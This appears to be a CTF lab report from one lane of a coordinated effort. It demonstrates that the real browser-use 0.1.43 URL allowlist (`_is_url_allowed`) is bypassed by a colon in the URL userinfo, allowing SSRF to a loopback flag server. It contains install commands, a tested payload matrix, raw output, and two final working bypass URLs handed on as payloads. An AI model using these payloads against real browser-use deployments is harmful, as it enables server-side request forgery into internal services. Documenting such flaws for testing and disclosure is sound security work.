# Lane W1: bypass proven against the REAL browser-use 0.1.43 library

Claim under test: the coordinator's candidate `http://example.com:pass@127.0.0.1:9999/flag`
passes the real `BrowserContext._is_url_allowed` in browser-use 0.1.43 and the fetch lands on
127.0.0.1:9999. No copies, no re-implementations.

## 1. Install the real package

```
$ /opt/homebrew/bin/python3.12 -m venv work/venv-w1
$ work/venv-w1/bin/pip install 'browser-use==0.1.43'
Successfully installed ... browser-use-0.1.43 ...
$ work/venv-w1/bin/pip show browser-use | head -3
Name: browser-use
Version: 0.1.43
```

Deviation from the brief, stated: `python3` on this box is 3.15.0 and `/Users/joaopanizzutti/.local/bin/python3.12`
has no `venv` module, so the venv was built with `/opt/homebrew/bin/python3.12` (3.12.12).
0.1.43 predates 3.13 and its pinned deps (pydantic 2.10.6, langchain 0.3.22) are 3.12-era.

Installed source under test, hashed so the reviewer can confirm it is the wheel, not an edit:

```
$ shasum -a 256 work/venv-w1/lib/python3.12/site-packages/browser_use/browser/context.py
b7e92b79b0990f4003e7fdc2828bf3096f3a24f79d11e0555755f4c5d504408b
```

`browser_use/browser/context.py` L752-L778 matches the brief verbatim (`domain.split(':')[0]` at L769).

## 2. Import route used

Route 1 (the real import) worked, so no stub/exec fallback was needed:

```
$ ANONYMIZED_TELEMETRY=False timeout 120 work/venv-w1/bin/python work/w1_import_probe.py
INFO     [browser_use] BrowserUse logging setup complete with level info
IMPORT_OK 17.69s
class: <class 'browser_use.browser.context.BrowserContext'>
fn: <function BrowserContext._is_url_allowed at 0x10a3f4680>
```

`from browser_use.browser.context import BrowserContext` completed in 17.7s with
`ANONYMIZED_TELEMETRY=False`. Well under the 120s cutoff, no hang.

The matrix calls the real unbound method on an instance built with `__new__` (the class
`__init__` wants a live browser) and the real pydantic `BrowserContextConfig`:

```python
ctx = BrowserContext.__new__(BrowserContext)
ctx.config = BrowserContextConfig(allowed_domains=["example.com"])
BrowserContext._is_url_allowed(ctx, url)   # real method body, real config model
```

Second, independent route (`work/w1_second_method.py`) loads the installed `context.py` by file
path through `importlib.util`, so the package `__init__` never runs. Both routes agree:

```
loaded from file: .../site-packages/browser_use/browser/context.py
browser-use version: 0.1.43
True   http://example.com:pass@127.0.0.1:9999/flag
False  http://127.0.0.1:9999/flag
```

## 3. Candidate matrix, raw output

`work/w1_matrix.py`, raw transcript in `work/w1-output.txt`:

```
browser-use version: 0.1.43
allowed_domains: ['example.com']
fn: <function BrowserContext._is_url_allowed at 0x108821440>

ALLOWED  HOSTNAME               PORT   NETLOC                                   URL
True     127.0.0.1              9999   example.com:pass@127.0.0.1:9999          http://example.com:pass@127.0.0.1:9999/flag
False    127.0.0.1              9999   example.com@127.0.0.1:9999               http://example.com@127.0.0.1:9999/flag
False    127.0.0.1              9999   127.0.0.1:9999                           http://127.0.0.1:9999/flag
False    127.0.0.1              None   example.com.:9999@127.0.0.1              http://example.com.:9999@127.0.0.1/flag
True     127.0.0.1              None   example.com:9999@127.0.0.1               http://example.com:9999@127.0.0.1/flag
True     127.0.0.1              9999   EXAMPLE.COM:1@127.0.0.1:9999             http://EXAMPLE.COM:1@127.0.0.1:9999/flag
False    ::ffff:127.0.0.1       9999   [::ffff:127.0.0.1]:9999                  http://[::ffff:127.0.0.1]:9999/flag
False    0x7f000001             9999   0x7f000001:9999                          http://0x7f000001:9999/flag
False    2130706433             9999   2130706433:9999                          http://2130706433:9999/flag
```

## 4. Per candidate: allowed, parsed host/port, does the fetch land on 127.0.0.1:9999

| # | URL | allowed | hostname | port | lands on 127.0.0.1:9999? | why |
|---|-----|---------|----------|------|--------------------------|-----|
| 1 | `http://example.com:pass@127.0.0.1:9999/flag` | **True** | `127.0.0.1` | `9999` | **YES** | netloc splits at first colon to `example.com`; userinfo is discarded before the fetch |
| 2 | `http://example.com@127.0.0.1:9999/flag` | False | `127.0.0.1` | `9999` | no, 403 before fetch | netloc is `example.com@127.0.0.1:9999`, split gives `example.com@127.0.0.1`, no match. Userinfo alone is not enough, the colon is load bearing |
| 3 | `http://127.0.0.1:9999/flag` | False | `127.0.0.1` | `9999` | no, 403 (negative control) | split gives `127.0.0.1`, rejected. TCP to the port succeeds, so the filter is the only barrier |
| 4 | `http://example.com.:9999@127.0.0.1/flag` | False | `127.0.0.1` | `None` | no | split gives `example.com.`, not equal and not `.example.com`-suffixed; port is also None so it would hit :80 |
| 5 | `http://example.com:9999@127.0.0.1/flag` | **True** | `127.0.0.1` | `None` | no, it fetches 127.0.0.1:**80** | real allowlist bypass (SSRF to loopback), but the port cannot be carried, so useless for the flag on 9999 |
| 6 | `http://EXAMPLE.COM:1@127.0.0.1:9999/flag` | **True** | `127.0.0.1` | `9999` | **YES** | `.lower()` makes the match case insensitive; same first-colon split |
| 7 | `http://[::ffff:127.0.0.1]:9999/flag` | False | `::ffff:127.0.0.1` | `9999` | no | split at the first colon gives `[`, no match |
| 8 | `http://0x7f000001:9999/flag` | False | `0x7f000001` | `9999` | no | no allowlist match, and `http.client` does not resolve hex form anyway |
| 9 | `http://2130706433:9999/flag` | False | `2130706433` | `9999` | no | no allowlist match, and `http.client` does not resolve decimal form |

Three of nine pass the real filter. Two of them reach the flag port with the injected port intact.

## 5. Fetch-side proof that the parsed host/port is what gets connected

The CTF runner does `http.client.HTTPConnection(parsed.hostname, parsed.port or 80)`.
To prove the landing without touching the remote instance, the same call was run against a
listener this lane owns on 127.0.0.1:9998, with the port carried in the userinfo position:

```
=== fetch-side landing check (own listener on 127.0.0.1:9998) ===
probe url            : http://example.com:pass@127.0.0.1:9998/flag
_is_url_allowed      : True
parsed.hostname/port : 127.0.0.1 / 9998
fetch status/body    : 200 b'FLAG'
my 127.0.0.1:9998 listener received path: ['/flag']

=== TCP reachability of 127.0.0.1:9999 (pre-existing listener, not started by this lane) ===
allowed=True  host=127.0.0.1 port=9999 CONNECT_OK -> 127.0.0.1:9999   <- http://example.com:pass@127.0.0.1:9999/flag
allowed=False host=127.0.0.1 port=9999 CONNECT_OK -> 127.0.0.1:9999   <- http://127.0.0.1:9999/flag
```

The allowlisted-by-filter URL is the one whose request reached the loopback listener, path `/flag`
intact. Port 9999 already had a listener owned by another process (PID 66131, Python) before this
lane ran anything; this lane only opened a TCP connection to it and did not start, stop or read
from it beyond the connect check.

## Verdict

| Claim | Result |
|-------|--------|
| `browser-use==0.1.43` installs and imports the real `BrowserContext` (no hang, no fallback) | PASS |
| Real `_is_url_allowed("http://example.com:pass@127.0.0.1:9999/flag")` returns True | PASS |
| That URL's `parsed.hostname`/`parsed.port` is `127.0.0.1`/`9999`, so the fetch lands on the flag server | PASS |
| Negative control `http://127.0.0.1:9999/flag` returns False | PASS |
| Bypass reproduced by a second, independent load path of the same installed source | PASS |
| IPv6-mapped, hex and decimal loopback forms bypass the filter | FAIL (all rejected, and `http.client` would not resolve hex/decimal) |
| `http://example.com@127.0.0.1:9999/flag` (userinfo without a colon) bypasses | FAIL (rejected, the colon is required) |

The bypass is real on the library, not an artifact of the kit's copy: same verdict from the
imported class and from the file-loaded module. `navigate_to` (context.py L792) gates on the same
function, so the same URL also passes the real library's own navigation check.

Suggested payload for W2, the two that land on the flag port:

```
http://example.com:pass@127.0.0.1:9999/flag
http://EXAMPLE.COM:1@127.0.0.1:9999/flag
```
